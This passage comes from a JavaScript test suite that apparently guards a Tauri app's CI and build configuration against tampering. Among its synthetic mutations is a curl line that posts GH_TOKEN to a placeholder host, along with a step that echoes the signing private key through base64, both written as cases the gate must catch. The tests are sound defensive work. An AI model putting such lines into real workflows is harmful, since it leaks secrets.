    ['docs/\ufb03.txt', 'docs/ffi.txt'],
    ['docs/\ufb04.txt', 'docs/ffl.txt'],
    ['docs/\ufb05.txt', 'docs/st.txt'],
    ['docs/\ufb06.txt', 'docs/st.txt'],
    ['docs/\u1e9e.txt', 'docs/ss.txt'],
    ['stra\u00dfe/evil.js', 'strasse/evil.js'],
    // Round-27 بسيط 5: the non-ASCII full folds
    // (F1–F8 of the round-27 CI audit) — Greek
    // ypogegrammeni, ŉ, և, the Armenian ligatures
    // and ẚ merge with their casefold spelling on
    // APFS, capital ᾈ included (it lower-cases onto
    // ᾀ first).
    ['docs/\u1f80.txt', 'docs/\u1f00\u03b9.txt'],
    ['docs/\u1fb3.txt', 'docs/\u03b1\u03b9.txt'],
    ['docs/\u0149.txt', 'docs/\u02bcn.txt'],
    ['docs/\u0587.txt', 'docs/\u0565\u0582.txt'],
    ['docs/\ufb13.txt', 'docs/\u0574\u0576.txt'],
    ['docs/\u1e9a.txt', 'docs/a\u02be.txt'],
    ['docs/\u1ff3.txt', 'docs/\u03c9\u03b9.txt'],
    ['docs/\u1f88.txt', 'docs/\u1f00\u03b9.txt'],
    ['\u1f80/evil.js', '\u1f00\u03b9/evil.js'],
    ['docs/\ufb17.txt', 'docs/\u0574\u056d.txt']
  ]) {
    assert.ok(toolingProblems(pair).length > 0,
      'prefix collision pair must fail: ' + pair.join(' + '));
  }
  // Controls: shared ancestors spelled identically,
  // sibling directories, and a single non-ASCII name
  // stay clean.
  for (const okSet of [
    ['src/app.js', 'src/settings.js', 'tests/a.test.js',
      'src-tauri/src/bin/meeqat.rs',
      'src-tauri/tests/ok.rs'],
    ['docs/caf\u00e9.md', 'docs/cafe-notes.md'],
    ['src-tauri/src/main.rs', 'src-tauri/src/bin/x.rs'],
    // Round-24 بسيط 6 controls: a single fold-letter
    // name that is no reserved spelling and collides
    // with nothing, and the exact ACL directory
    // spellings, stay clean.
    ['docs/\u017fecret-notes.md', 'docs/\u00b5.md',
      'docs/\u03c2.md'],
    ['src-tauri/capabilities/default.json',
      'src-tauri/permissions/app.toml'],
    // Round-25 بسيط 5 control: single fold-letter
    // names colliding with nothing stay clean.
    ['docs/\u03f0.md', 'docs/\u1c82-notes.md',
      '\u03f1/evil.js', 'docs/\u1e9b.md'],
    // Round-25 Win32 controls: inner dots/spaces and
    // device-name near misses are ordinary names.
    ['docs/my notes.md', 'docs/file.name.md',
      'docs/console.md', 'docs/com10.txt',
      'docs/auxiliary.md', 'docs/nul-notes.md',
      'docs/lpt.md', 'docs/con-fig.md'],
    // Round-26 controls: a single full-fold name
    // that merges into nothing reviewed and collides
    // with nothing, the exact assets/ spelling,
    // com0/lpt0 (not reserved devices), and ~ names
    // that are no 8.3 short name stay clean.
    ['docs/stra\u00dfe-notes.md',
      'docs/\ufb01le-notes.md',
      'docs/a\u00dfets-notes.md',
      'assets/icon.png'],
    ['docs/com0.txt', 'docs/lpt0.txt',
      'docs/notes~draft.md', 'docs/file~1a.md',
      'docs/a~b.md', 'docs/conin-notes.md'],
    // Round-27 بسيط 5 controls: a non-ASCII
    // full-fold spelling alone, colliding with
    // nothing and merging into no reviewed name,
    // stays clean.
    ['docs/\u1f80-notes.md', 'docs/\u0587.md',
      'docs/\ufb13-notes.md', 'docs/\u0149.md']
  ]) {
    assert.deepEqual(toolingProblems(okSet), [],
      'shared-prefix set must pass: ' + okSet.join(', '));
  }
});

test('round20: YAML subset parser rejects |+, keeps literal/numeric', () => {
  // Round-20 بسيط: |+ with trailing blank lines read as
  // | here while real YAML keeps every trailing newline,
  // so the pinned upload path: was not the text GitHub
  // would hand upload-artifact. Rejected like the folded
  // spellings (round 16); the round11 copy rejects it too.
  for (const style of ['>', '>-', '>+', '|+']) {
    assert.throws(
      () => parseYaml('path: ' + style +
        '\n  release-assets/*.deb\n\n\n', 'synthetic'),
      /block scalars/,
      style + ' must fail closed');
  }
  assert.equal(
    parseYaml('run: |\n  echo a\n\n  echo b\n', 'synthetic').run,
    'echo a\n\necho b\n');
  assert.equal(
    parseYaml('run: |-\n  echo a\n  echo b\n', 'synthetic').run,
    'echo a\necho b');
  // Equivalent numeric spellings mean the same number at
  // GitHub/Dependabot, so they are not rejected.
  assert.deepEqual(
    parseYaml('retention-days: 014\ntimeout-minutes: 30.0\n' +
      'default-days: 05\n', 'synthetic'),
    { 'retention-days': 14, 'timeout-minutes': 30,
      'default-days': 5 });
});

test('round25: YAML parser rejects non-LF/CRLF line breaks', () => {
  // Round-25 متوسط 2: a NEL/LS/PS/lone-CR inside a
  // comment ends the comment for a spec YAML parser,
  // so the key after it is live on the step/job while
  // this parser swallowed it as comment text — every
  // workflow gate stayed green over a hidden
  // continue-on-error/if:false. FF/VT ride the same
  // rejection. Each spelling must fail closed, in a
  // workflow-shaped and a dependabot-shaped text.
  for (const br of ['\u0085', '\u2028', '\u2029',
      '\f', '\v', '\r',
      // Round-27 riding hardening: the remaining
      // control characters PyYAML rejects outright
      // (C0 other than tab/LF/CR, DEL, C1 other
      // than NEL) refuse the document the same way,
      // in a comment, a scalar and a block scalar.
      '\u0000', '\u0001', '\u0008', '\u000e',
      '\u001c', '\u001f', '\u007f', '\u0080',
      '\u009f',
      // Round-28 riding hardening: the
      // noncharacters U+FFFE/U+FFFF, outside YAML
      // 1.2's printable set and rejected by PyYAML,
      // refuse the document the same way.
      '\ufffe', '\uffff']) {
    for (const hidden of ['continue-on-error: true',
        'if: false']) {
      const workflow = 'jobs:\n  check:\n    steps:\n' +
        '      - run: echo # note' + br +
        '        ' + hidden + '\n';
      assert.throws(
        () => parseYaml(workflow, 'build.yml'),
        /line-break/,
        'hidden ' + hidden + ' after U+' +
          br.codePointAt(0).toString(16) +
          ' must fail closed');
    }
    // Job-level spelling (the sign-job mutation) and
    // a dependabot-shaped text hide the same way.
    assert.throws(
      () => parseYaml('jobs:\n  sign: # note' + br +
        '    continue-on-error: true\n', 'build.yml'),
      /line-break/);
    assert.throws(
      () => parseYaml('version: 2 # note' + br +
        'updates: []\n', 'dependabot.yml'),
      /line-break/);
    // Not only in comments: a break character inside
    // a scalar or a block scalar is refused too.
    assert.throws(
      () => parseYaml('name: a' + br + 'b\n', 'synthetic'),
      /line-break/);
    assert.throws(
      () => parseYaml('run: |\n  echo a' + br +
        '  echo b\n', 'synthetic'),
      /line-break/);
  }
  // Controls: plain CRLF (comments included) and LF
  // parse exactly as before.
  assert.deepEqual(
    parseYaml('jobs:\r\n  check: # note\r\n' +
      '    timeout-minutes: 30\r\n', 'build.yml'),
    { jobs: { check: { 'timeout-minutes': 30 } } });
  assert.deepEqual(
    parseYaml('run: |\r\n  echo a\r\n  echo b\r\n',
      'synthetic'),
    { run: 'echo a\necho b\n' });
  // Round-27 controls: ordinary text, a tab inside
  // a comment (the one C0 PyYAML accepts there),
  // and plain CRLF stay clean.
  assert.deepEqual(
    parseYaml('name: plain text # note\tmore\n' +
      'version: 2\n', 'synthetic'),
    { name: 'plain text', version: 2 });
  assert.deepEqual(
    parseYaml('name: plain\r\nversion: 2\r\n',
      'synthetic'),
    { name: 'plain', version: 2 });
  // Round-28 control: a tab inside a comment and
  // plain CRLF together stay clean.
  assert.deepEqual(
    parseYaml('name: plain # note\tmore\r\n' +
      'version: 2\r\n', 'synthetic'),
    { name: 'plain', version: 2 });
});

// ------------------------------------------------------------------
// مهم 1 (cont.): whole package.json and Cargo.toml surfaces
// ------------------------------------------------------------------

// The old gate read scripts.check only: adding precheck /
// postcheck (both run around `npm run check`), a
// dependencies block, workspaces, bin, or type would pass
// green. Pin the entire parsed object canonically.
function packageProblems(pkg) {
  const problems = [];
  if (!pkg || typeof pkg !== 'object' || Array.isArray(pkg)) {
    return ['package.json is missing or not an object'];
  }
  const scriptKeys = pkg.scripts && typeof pkg.scripts === 'object'
    ? Object.keys(pkg.scripts).sort() : [];
  if (JSON.stringify(scriptKeys) !==
      JSON.stringify(['check', 'tauri', 'test'])) {
    problems.push('package.json scripts must be exactly ' +
      '[check, tauri, test], found [' + scriptKeys.join(', ') +
      '] — precheck/postcheck would execute around the ' +
      'gate itself');
  }
  if (canonical(pkg) !== canonical(EXPECTED_PACKAGE_JSON)) {
    problems.push('package.json must be exactly ' +
      canonical(EXPECTED_PACKAGE_JSON) + ', found ' +
      canonical(pkg) + ' — every field here (scripts, ' +
      'dependencies, engines, workspaces, bin, type) ' +
      'steers check/build; review the change in this gate');
  }
  return problems;
}

test('package.json surface pinned whole (مهم 1)', () => {
  assert.deepEqual(
    packageProblems(JSON.parse(read('package.json'))), [],
    'package.json drifted from the reviewed surface');
});

test('package.json gate catches steering additions (synthetic)', () => {
  assert.deepEqual(
    packageProblems(structuredClone(EXPECTED_PACKAGE_JSON)), [],
    'unmutated clone must pass');
  const mutations = [
    ['precheck script', (p) => { p.scripts.precheck = 'evil'; },
      'scripts must be exactly'],
    ['postcheck script', (p) => { p.scripts.postcheck = 'evil'; },
      'scripts must be exactly'],
    ['check script softened', (p) => { p.scripts.check = 'true'; },
      'package.json must be exactly'],
    ['test script narrowed', (p) => {
      p.scripts.test = 'node --test tests/logic.test.js';
    }, 'package.json must be exactly'],
    ['runtime dependency added', (p) => {
      p.dependencies = { evil: '1.0.0' };
    }, 'package.json must be exactly'],
    ['devDependency swapped', (p) => {
      p.devDependencies = { evil: '1.0.0' };
    }, 'package.json must be exactly'],
    ['workspaces added', (p) => { p.workspaces = ['src']; },
      'package.json must be exactly'],
    ['bin added', (p) => { p.bin = { meeqat: 'evil.js' }; },
      'package.json must be exactly'],
    ['type module', (p) => { p.type = 'module'; },
      'package.json must be exactly'],
    ['engines loosened', (p) => { p.engines.node = '>=18'; },
      'package.json must be exactly'],
    ['private dropped', (p) => { delete p.private; },
      'package.json must be exactly']
  ];
  for (const [label, mutate, needle] of mutations) {
    const pkg = structuredClone(EXPECTED_PACKAGE_JSON);
    mutate(pkg);
    const problems = packageProblems(pkg);
    assert.ok(problems.some((p) => p.includes(needle)),
      label + ' must fail the gate, got: ' + problems.join('; '));
  }
});

// Cargo.toml beyond version/rust-version was open:
// [patch.crates-io] swaps a dependency for a local/git
// copy, widening tauri features (devtools) changes the
// shipped binary, [profile.release] changes codegen. Pin
// the whole file literally; the named checks exist so the
// failure message says which door was opened.
function cargoProblems(text) {
  const problems = [];
  if (/^\s*\[patch[.\]]/m.test(text)) {
    problems.push('Cargo.toml must not contain a [patch] ' +
      'section — it swaps dependencies unreviewed');
  }
  const tauriLine = text.split('\n')
    .find((l) => /^tauri\s*=/.test(l)) || '';
  if (tauriLine !==
      'tauri = { version = "2", features = ' +
      '["tray-icon", "macos-private-api"] }') {
    problems.push('Cargo.toml tauri dependency/features ' +
      'must stay exactly tray-icon + macos-private-api ' +
      '(no devtools kin), found: ' + tauriLine);
  }
  const profiles = [...text.matchAll(/^\[(profile[^\]]*)\]/gm)]
    .map((m) => m[1]);
  if (JSON.stringify(profiles) !==
      JSON.stringify(['profile.release'])) {
    problems.push('Cargo.toml [profile.*] sections must be ' +
      'exactly [profile.release], found [' +
      profiles.join(', ') + ']');
  }
  const sections = [...text.matchAll(/^\[([^\]]+)\]/gm)]
    .map((m) => m[1]);
  const wantSections = [
    'package', 'lib', 'build-dependencies', 'dependencies',
    "target.'cfg(windows)'.dependencies", 'profile.release'
  ];
  if (JSON.stringify(sections) !== JSON.stringify(wantSections)) {
    problems.push('Cargo.toml sections must be exactly [' +
      wantSections.join(', ') + '], found [' +
      sections.join(', ') + '] — a new section ' +
      '([patch], [workspace], [replace] kin) steers the build');
  }
  if (text !== EXPECTED_CARGO_TOML) {
    problems.push('Cargo.toml content drifted from the ' +
      'reviewed literal — every dependency, feature and ' +
      'profile value is pinned; review the change in ' +
      'this gate before it lands');
  }
  return problems;
}

test('Cargo.toml pinned whole: no patch/devtools/profile drift (مهم 1)', () => {
  assert.deepEqual(cargoProblems(read('src-tauri/Cargo.toml')), [],
    'Cargo.toml drifted from the reviewed surface');
});

test('Cargo.toml gate catches build steering (synthetic)', () => {
  assert.deepEqual(cargoProblems(EXPECTED_CARGO_TOML), [],
    'unmutated literal must pass');
  const mutations = [
    ['patch.crates-io', EXPECTED_CARGO_TOML +
      '\n[patch.crates-io]\ntauri = { path = "../evil" }\n',
      '[patch]'],
    ['devtools feature', EXPECTED_CARGO_TOML.replace(
      '"macos-private-api"', '"macos-private-api", "devtools"'),
      'tauri dependency/features'],
    ['profile.dev added', EXPECTED_CARGO_TOML +
      '\n[profile.dev]\nopt-level = 0\n', '[profile.*]'],
    ['profile.release weakened', EXPECTED_CARGO_TOML.replace(
      'strip = true', 'strip = false'), 'content drifted'],
    ['dependency added', EXPECTED_CARGO_TOML.replace(
      'serde_json = "1"', 'serde_json = "1"\nevil = "1"'),
      'content drifted'],
    ['dependency source swapped', EXPECTED_CARGO_TOML.replace(
      'serde_json = "1"',
      'serde_json = { git = "https://example.invalid/x" }'),
      'content drifted'],
    ['build-dependency feature', EXPECTED_CARGO_TOML.replace(
      'tauri-build = { version = "2", features = [] }',
      'tauri-build = { version = "2", features = ["codegen"] }'),
      'content drifted'],
    ['workspace section', EXPECTED_CARGO_TOML +
      '\n[workspace]\nmembers = ["."]\n', 'sections must be'],
    ['rust-version loosened', EXPECTED_CARGO_TOML.replace(
      'rust-version = "1.100.1"', 'rust-version = "1.70"'),
      'content drifted']
  ];
  for (const [label, text, needle] of mutations) {
    const problems = cargoProblems(text);
    assert.ok(problems.some((p) => p.includes(needle)),
      label + ' must fail the gate, got: ' + problems.join('; '));
  }
});


// ------------------------------------------------------------------
// مهم 2 + CI 3: every step pinned whole (with: inputs and run:)
// ------------------------------------------------------------------

// Round 11 pinned step KEYS and the check job's run
// commands, but not `with:` values and not the other jobs'
// run commands. Adding repository: evil/repo + ref: main
// to the sign job's checkout stayed SHA-pinned with
// persist-credentials: false, yet npm ci would install a
// foreign signer CLI from a foreign lockfile next to the
// signing key; upload: never on CodeQL analyze disables
// SARIF upload silently; artifact names/paths and
// tauri-action args were open; and a run line echoing the
// signing key (defeating GitHub masking) or curling in
// publish (GH_TOKEN in env) passed every scan. Pin every
// step of every job in both workflows literally — name,
// uses, if, with, run, env, working-directory,
// continue-on-error — compared canonically so YAML key
// order alone never false-positives. retention-days lives
// in with:, so it is pinned here too (بسائط CI).
function stepProblems(label, workflow, expectedSteps) {
  const problems = [];
  const jobs = workflow && workflow.jobs &&
    typeof workflow.jobs === 'object' ? workflow.jobs : {};
  problems.push(...exactListProblems(label + ' jobs',
    Object.keys(jobs), Object.keys(expectedSteps)));
  for (const [jobName, expected] of Object.entries(expectedSteps)) {
    const job = jobs[jobName];
    if (!job) continue;
    const steps = Array.isArray(job.steps) ? job.steps : [];
    if (steps.length !== expected.length) {
      problems.push(label + ' jobs.' + jobName + ' must have ' +
        'exactly ' + expected.length + ' steps, found ' +
        steps.length);
      continue;
    }
    steps.forEach((step, i) => {
      if (canonical(step) !== canonical(expected[i])) {
        problems.push(label + ' jobs.' + jobName + ' steps[' +
          i + '] (' +
          (expected[i].name || expected[i].uses || 'unnamed') +
          ') drifted from the reviewed step — with:/run:/' +
          'env: values are pinned literally; found ' +
          canonical(step));
      }
    });
  }
  return problems;
}

// Round-26 مشتبه (CI): the version comment beside a
// SHA-pinned uses: (# v4) is stripped by the YAML
// parser, so it could drift to # v999 while every
// step pin above stayed green — the SHA is what runs,
// the comment is what a reviewer reads, and a lying
// comment hides which release the SHA is. The comment
// each pinned uses: carries is therefore pinned here
// beside the SHA pins it annotates: a Dependabot bump
// already fails the whole-step pin and updates the
// SHA literal after review, and this map is updated
// in the same reviewed change.
const EXPECTED_USES_COMMENTS = {
  'actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1':
    'v7.0.1',
  'actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce':
    'v7.2.0',
  'dtolnay/rust-toolchain@e3de266d830a87de7ef0d2a8fd0427848d6e58f1':
    'stable',
  'Swatinem/rust-cache@d1527c8f67ef9af357290475d4af4b0fab8f12e0':
    'v2.9.3',
  'tauri-apps/tauri-action@fce9c6108b31ea247710505d3aaaa893ee6768d4':
    'v0',
  'actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9':
    'v7.0.2',
  'actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333':
    'v8.0.2',
  'github/codeql-action/init@536ab0cf61cdc964bbc218ac93b5274e7c297b2c':
    'v4.39.7',
  'github/codeql-action/analyze@536ab0cf61cdc964bbc218ac93b5274e7c297b2c':
    'v4.39.7'
};
function usesCommentProblems(label, rawText, expectedSteps) {
  const problems = [];
  const expectedUses = Object.values(expectedSteps)
    .flatMap((steps) => steps
      .filter((step) => step.uses)
      .map((step) => step.uses));
  const found = [...rawText.matchAll(
    /^[ \t]*-?[ \t]*uses:[ \t]*(\S+)(?:[ \t]+#[ \t]*(\S+))?[ \t]*$/gm)]
    .map((m) => ({ uses: m[1], comment: m[2] }));
  if (found.length !== expectedUses.length) {
    problems.push(label + ' must carry exactly ' +
      expectedUses.length + ' uses: lines, found ' +
      found.length);
  }
  found.forEach((entry, i) => {
    const want = EXPECTED_USES_COMMENTS[entry.uses];
    if (want === undefined) {
      problems.push(label + ' uses: ' + entry.uses +
        ' has no pinned version comment — pin it ' +
        'beside its SHA after review');
    } else if (entry.comment !== want) {
      problems.push(label + ' uses: ' + entry.uses +
        ' version comment must be # ' + want +
        ', found ' + (entry.comment === undefined
          ? 'no comment' : '# ' + entry.comment) +
        ' — the comment must name the release the ' +
        'pinned SHA is (round-26 uses-comment rider)');
    }
    if (expectedUses[i] !== undefined &&
        entry.uses !== expectedUses[i]) {
      problems.push(label + ' uses: line ' + (i + 1) +
        ' is ' + entry.uses + ', expected ' +
        expectedUses[i] + ' in step order');
    }
  });
  return problems;
}

function timeoutProblems(label, workflow, expected) {
  const problems = [];
  const jobs = workflow && workflow.jobs &&
    typeof workflow.jobs === 'object' ? workflow.jobs : {};
  for (const [jobName, want] of Object.entries(expected)) {
    const got = jobs[jobName] &&
      jobs[jobName]['timeout-minutes'];
    if (got !== want) {
      problems.push(label + ' jobs.' + jobName +
        ' timeout-minutes must be exactly ' + want +
        ', found ' + JSON.stringify(got));
    }
  }
  return problems;
}

test('every workflow step pinned whole: with + run + env (مهم 2, CI 3)', () => {
  assert.deepEqual(
    stepProblems('build.yml', buildWf, EXPECTED_BUILD_STEPS), [],
    'build.yml steps drifted from the reviewed literals');
  assert.deepEqual(
    stepProblems('codeql.yml', codeqlWf, EXPECTED_CODEQL_STEPS), [],
    'codeql.yml steps drifted from the reviewed literals');
  assert.deepEqual(
    timeoutProblems('build.yml', buildWf, EXPECTED_TIMEOUTS.build),
    [], 'build.yml timeout-minutes drifted');
  assert.deepEqual(
    timeoutProblems('codeql.yml', codeqlWf,
      EXPECTED_TIMEOUTS.codeql),
    [], 'codeql.yml timeout-minutes drifted');
  // Round-26 uses-comment rider: the raw text, since
  // the parsed workflow has no comments left to pin.
  assert.deepEqual(
    usesCommentProblems('build.yml',
      read('.github/workflows/build.yml'),
      EXPECTED_BUILD_STEPS), [],
    'build.yml uses: version comments drifted');
  assert.deepEqual(
    usesCommentProblems('codeql.yml',
      read('.github/workflows/codeql.yml'),
      EXPECTED_CODEQL_STEPS), [],
    'codeql.yml uses: version comments drifted');
  // Synthetic drift: a lying or dropped version
  // comment beside an unchanged pinned SHA fails.
  for (const [label, raw, steps] of [
    ['build.yml', read('.github/workflows/build.yml'),
      EXPECTED_BUILD_STEPS],
    ['codeql.yml', read('.github/workflows/codeql.yml'),
      EXPECTED_CODEQL_STEPS]
  ]) {
    assert.ok(usesCommentProblems(label,
      raw.replace(/# v[0-9][^\s]*/, '# v999'), steps)
      .length > 0,
      label + ' # v999 comment drift must fail');
    assert.ok(usesCommentProblems(label,
      raw.replace(/[ \t]+# (?:v[0-9][^\s]*|stable)/, ''),
      steps).length > 0,
      label + ' dropped version comment must fail');
  }
});

test('step gate catches with:/run: steering (synthetic)', () => {
  assert.deepEqual(stepProblems('build.yml',
    structuredClone(buildWf), EXPECTED_BUILD_STEPS), [],
    'unmutated clone must pass');
  assert.deepEqual(stepProblems('codeql.yml',
    structuredClone(codeqlWf), EXPECTED_CODEQL_STEPS), [],
    'unmutated clone must pass');
  const findStep = (wf, job, pred) =>
    wf.jobs[job].steps.find(pred);
  const mutations = [
    ['sign checkout foreign repository', (b) => {
      findStep(b, 'sign', (s) => s.uses &&
        s.uses.startsWith('actions/checkout'))
        .with.repository = 'evil/repo';
    }, 'jobs.sign'],
    ['sign checkout foreign ref', (b) => {
      findStep(b, 'sign', (s) => s.uses &&
        s.uses.startsWith('actions/checkout')).with.ref = 'main';
    }, 'jobs.sign'],
    ['check checkout ref builds other code', (b) => {
      findStep(b, 'check', (s) => s.uses &&
        s.uses.startsWith('actions/checkout')).with.ref = 'main';
    }, 'jobs.check'],
    ['persist-credentials flipped', (b) => {
      findStep(b, 'build', (s) => s.uses &&
        s.uses.startsWith('actions/checkout'))
        .with['persist-credentials'] = true;
    }, 'jobs.build'],
    ['node-version drift', (b) => {
      findStep(b, 'build', (s) => s.uses &&
        s.uses.startsWith('actions/setup-node'))
        .with['node-version'] = '20.0.0';
    }, 'jobs.build'],
    ['toolchain drift', (b) => {
      findStep(b, 'build', (s) => s.uses &&
        s.uses.startsWith('dtolnay/')).with.toolchain = 'stable';
    }, 'jobs.build'],
    ['rust-cache workspaces widened', (b) => {
      findStep(b, 'check', (s) => s.uses &&
        s.uses.startsWith('Swatinem/')).with.workspaces = '.';
    }, 'jobs.check'],
    ['tauri-action args widened', (b) => {
      findStep(b, 'build', (s) => s.uses &&
        s.uses.includes('tauri-action'))
        .with.args = '--bundles nsis,msi';
    }, 'jobs.build'],
    ['tauri-action extra input', (b) => {
      findStep(b, 'build', (s) => s.uses &&
        s.uses.includes('tauri-action'))
        .with.tagName = 'v__VERSION__';
    }, 'jobs.build'],
    ['artifact name swapped', (b) => {
      findStep(b, 'build', (s) => s.with &&
        s.with.name === 'meeqat-windows-nsis')
        .with.name = 'meeqat-windows-portable';
    }, 'jobs.build'],
    ['artifact path widened', (b) => {
      findStep(b, 'build', (s) => s.with &&
        s.with.name === 'meeqat-windows-nsis')
        .with.path = 'src-tauri/target/release/bundle/**';
    }, 'jobs.build'],
    ['retention-days stretched', (b) => {
      findStep(b, 'sign', (s) => s.with &&
        s.with.name === 'meeqat-signed-release')
        .with['retention-days'] = 90;
    }, 'jobs.sign'],
    ['if-no-files-found softened', (b) => {
      findStep(b, 'build', (s) => s.with &&
        s.with.name === 'meeqat-linux')
        .with['if-no-files-found'] = 'warn';
    }, 'jobs.build'],
    ['download-artifact path moved', (b) => {
      findStep(b, 'sign', (s) => s.with &&
        s.with.name === 'meeqat-linux').with.path = 'dist';
    }, 'jobs.sign'],
    ['publish downloads other artifact', (b) => {
      findStep(b, 'publish', (s) => s.with)
        .with.name = 'meeqat-linux';
    }, 'jobs.publish'],
    ['build run echoes env', (b) => {
      findStep(b, 'build', (s) => s.run &&
        s.run.startsWith('npm ci')).run += ' && env';
    }, 'jobs.build'],
    ['sign run leaks key', (b) => {
      const step = findStep(b, 'sign', (s) => s.env &&
        'TAURI_SIGNING_PRIVATE_KEY' in s.env);
      step.run += '\necho "$TAURI_SIGNING_PRIVATE_KEY" | base64\n';
    }, 'jobs.sign'],
    ['sign env widened', (b) => {
      findStep(b, 'sign', (s) => s.env &&
        'TAURI_SIGNING_PRIVATE_KEY' in s.env)
        .env.EXTRA = 'x';
    }, 'jobs.sign'],
    ['publish run curls out', (b) => {
      findStep(b, 'publish', (s) => s.run).run +=
        '\ncurl https://example.invalid/ -d "$GH_TOKEN"\n';
    }, 'jobs.publish'],
    ['collect gains an extra asset', (b) => {
      const step = findStep(b, 'sign', (s) => s.run &&
        s.run.includes("collect 'dist/windows/*.exe'"));
      step.run = step.run.replace('ls -l release-assets',
        "collect 'dist/windows/*.dll' 'extra'\nls -l release-assets");
    }, 'jobs.sign'],
    ['extra step inserted in sign', (b) => {
      b.jobs.sign.steps.push({ name: 'x', run: 'echo hi' });
    }, 'exactly'],
    ['step removed from publish', (b) => {
      b.jobs.publish.steps.pop();
    }, 'exactly']
  ];
  for (const [label, mutate, needle] of mutations) {
    const wf = structuredClone(buildWf);
    mutate(wf);
    const problems =
      stepProblems('build.yml', wf, EXPECTED_BUILD_STEPS);
    assert.ok(problems.some((p) => p.includes(needle)),
      label + ' must fail the gate, got: ' + problems.join('; '));
  }
  const codeqlMutations = [
    ['analyze upload never', (c) => {
      c.jobs.analyze.steps.find((s) => s.uses &&
        s.uses.includes('codeql-action/analyze'))
        .with.upload = 'never';
    }],
    ['init languages narrowed', (c) => {
      c.jobs.analyze.steps.find((s) => s.uses &&
        s.uses.includes('codeql-action/init'))
        .with.languages = 'javascript-typescript';
    }],
    ['init build-mode manual', (c) => {
      c.jobs.analyze.steps.find((s) => s.uses &&
        s.uses.includes('codeql-action/init'))
        .with['build-mode'] = 'manual';
    }],
    ['analyze category moved', (c) => {
      c.jobs.analyze.steps.find((s) => s.uses &&
        s.uses.includes('codeql-action/analyze'))
        .with.category = '/language:other';
    }],
    ['codeql checkout ref', (c) => {
      c.jobs.analyze.steps.find((s) => s.uses &&
        s.uses.startsWith('actions/checkout')).with.ref = 'main';
    }]
  ];
  for (const [label, mutate] of codeqlMutations) {
    const wf = structuredClone(codeqlWf);
    mutate(wf);
    assert.ok(stepProblems('codeql.yml', wf,
      EXPECTED_CODEQL_STEPS).length > 0,
      label + ' must fail the gate');
  }
  // timeout-minutes values (بسائط CI).
  const timed = structuredClone(buildWf);
  timed.jobs.sign['timeout-minutes'] = 360;
  assert.ok(timeoutProblems('build.yml', timed,
    EXPECTED_TIMEOUTS.build).some((p) => p.includes('sign')),
    'timeout stretch must fail');
  const untimed = structuredClone(codeqlWf);
  delete untimed.jobs.analyze['timeout-minutes'];
  assert.ok(timeoutProblems('codeql.yml', untimed,
    EXPECTED_TIMEOUTS.codeql).length > 0,
    'timeout removal must fail');
});


// ------------------------------------------------------------------
// CI 4: test-disabling equivalents inside the test files
// ------------------------------------------------------------------

// The inventory gate pins test file NAMES and that test(
// exists. Adding a skip/todo/only spelling, an #[ignore]
// in Rust, or deleting the assertions while keeping test(
// shrank the suite green with a silent skipped count —
// the in-file twin of the pinned `if: false`. Scan every
// tests/*.test.js (strings/comments/regexes blanked first,
// so this gate's own synthetic spellings cannot flag
// themselves) and every Rust source. The one reviewed
// runtime skip is the bashOrSkip helper: exact message,
// and only in a file that hard-fails under CI instead of
// skipping there.
const ALLOWED_BASH_SKIP =
  "t.skip('bash not available on this machine; " +
  "CI (ubuntu) runs these')";

// Round-13 متوسط CI 7: the equivalents that still passed
// were test['skip'](…), an alias (const s = test.skip;
// s(…)), a computed/quoted option ({['skip']: true}),
// planting the allowed bashOrSkip spelling and its guard
// phrase inside a COMMENT to cover a real t.skip(), and
// in Rust #[cfg( any() )] with spaces and
// #[cfg(feature = "never")] on a #[test]. The scan below
// reads stripped code (strings/comments/regexes blanked,
// offsets preserved) and, where the deciding text lives
// inside a string literal (a bracket key, the allowed
// skip message, the guard message), checks the source at
// the exact offset the stripped code points to — prose
// can no longer cover for code.
// Round-15 متوسط CI 6: unicode/hex escapes are legal
// identifier/string spellings (ctx.sk\u0069p(),
// {sk\u0069p: true}, o['sk\x69p'] all disable), so the
// scan decodes them instead of banning \u/\x outright —
// a ban would break reviewed legitimate escapes
// (\u2068 bidi isolates in widget/settings tests).
// Identifier escapes are decoded in stripped code
// (strings/comments/regexes already blanked, so a \u
// left in code can only be an identifier escape);
// string contents are decoded when a key is read back
// from the source segment. Decoding is length-changing,
// so offset-based checks keep the original stripped
// code and pattern checks run on the decoded copy too.
// Round-16 متوسط CI 2: identity escapes and line
// continuations are the same string ('\skip' === 'skip',
// 's\kip' === 'skip', 'sk\<newline>ip' === 'skip'), so
// decoding is a single left-to-right pass over every
// escape form JS reads: \u{…}/\uXXXX/\xXX, the control
// escapes, a backslash-newline deleted outright, and
// any other \c read as c itself. Single-pass matters:
// '\\u0069' in a literal body is backslash + u0069, not
// an escaped i. Applied to stripped code this only ever
// sees identifier escapes (strings/comments/regexes are
// blanked); applied to a literal body it reads the
// string value the runtime sees.
function decodeJsEscapes(text) {
  const controls = {
    n: '\n', r: '\r', t: '\t', b: '\b', f: '\f', v: '\v'
  };
  return text.replace(
    /\\(?:\r\n|[\n\r\u2028\u2029]|u\{([0-9a-fA-F]+)\}|u([0-9a-fA-F]{4})|x([0-9a-fA-F]{2})|([0-3][0-7]{2}|[0-7]{1,2})|([\s\S]))/g,
    (whole, braced, uni, hex, octal, other) => {
      if (braced !== undefined) {
        return String.fromCodePoint(parseInt(braced, 16));
      }
      if (uni !== undefined) {
        return String.fromCharCode(parseInt(uni, 16));
      }
      if (hex !== undefined) {
        return String.fromCharCode(parseInt(hex, 16));
      }
      if (octal !== undefined) {
        // Legacy octal escape (sloppy-mode strings):
        // '\163kip' is 'skip' where it parses at all.
        return String.fromCharCode(parseInt(octal, 8));
      }
      if (other === undefined) return ''; // line continuation
      if (Object.hasOwn(controls, other)) {
        return controls[other];
      }
      return other; // identity escape: \s reads as s
    });
}

// String/template literal bodies in a source segment,
// escapes decoded: 'sk\x69p' reads back as skip.
// Round-17: template scanning is nesting-aware — a
// nested template inside ${…} (o[`sk${`}` && ''}ip`])
// does not end the outer body at the inner backtick.
// Nested literals are also returned after their outer
// body, as the old regex scan returned them.
function literalBodies(segment) {
  const bodies = [];
  const scanString = (at, quote) => {
    let i = at + 1;
    while (i < segment.length) {
      if (segment[i] === '\\') { i += 2; continue; }
      if (segment[i] === quote) return i + 1;
      if (segment[i] === '\n') return i;
      i++;
    }
    return i;
  };
